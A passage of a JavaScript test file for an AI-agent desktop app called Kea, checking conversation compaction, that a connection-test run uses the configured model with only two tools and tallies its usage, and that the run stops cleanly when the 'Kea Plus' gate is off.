  compact(messages, 150000);
  assert.ok(sizeOf(messages) <= 150000);
  assert.equal(messages[0].content, 'THE TASK');
  assert.match(messages[2].content[0].content, /removed to save room/);
  assert.equal(messages.at(-1).content[0].content, big, 'the newest results are whole');
  assert.ok(!JSON.stringify(messages[2]).includes('"image"'), 'a picture already looked at is not sent again');
});

// ---------- The same run through runner.cjs ----------
test('runner.cjs starts the run on the AI, never Claude Code, and says plainly when the AI can’t run', async () => {
  const cwd = scanFolder('runner').cwd;
  claudeCode.findClaude = async () => 'C:/fake/claude.exe'; // Claude Code is "installed": it must still not be started
  workspace.findUv = async () => 'C:/fake/uv.exe';
  workspace.ensureTools = async () => ({ ok: true });
  workspace.prepare = () => cwd;
  workspace.engineEnv = () => ({ PATH: 'x' });
  reset((body, n) => (n === 1 ? { calls: [{ name: 'mcp__kea__kea_progress', input: { message: 'Connection test' } }] } : { text: 'The class site isn’t set up yet.' }));
  const entry = await runner.run('probe');
  assert.equal(entry.ok, true, entry.summary);
  assert.equal(entry.summary, 'The class site isn’t set up yet.');
  assert.equal(entry.turns, 2);
  assert.ok(entry.steps.some((s) => s.message === 'Connection test'), 'the progress tool reached Kea');
  assert.equal(seen.length, 2);
  assert.deepEqual(seen[0].body.tools.map((t) => t.function.name), ['mcp__kea__d2l_status', 'mcp__kea__kea_progress'], 'only the connection test’s tools');
  assert.match(userTexts(seen[0].body)[0], /This is a connection test from Kea/);
  // Counted under the AI's provider and model, in the run's long-standing name.
  const tally = JSON.stringify(require('../../electron/core/governor/usageTally.cjs').rows());
  assert.ok(tally.includes('own:local:test-model'), tally);
  assert.ok(tally.includes('scholar.probe'), tally);

  // Kea Plus off: the run stops with the reason. No Claude Code, no shared Claude, nothing sent.
  O._test.setGate(() => false);
  seen.length = 0;
  try {
    const no = await runner.run('probe');
    assert.equal(no.ok, false);
    assert.match(no.summary, /Kea Plus/);
    assert.equal(seen.length, 0);
  } finally {
    O._test.setGate(() => true);
  }
});
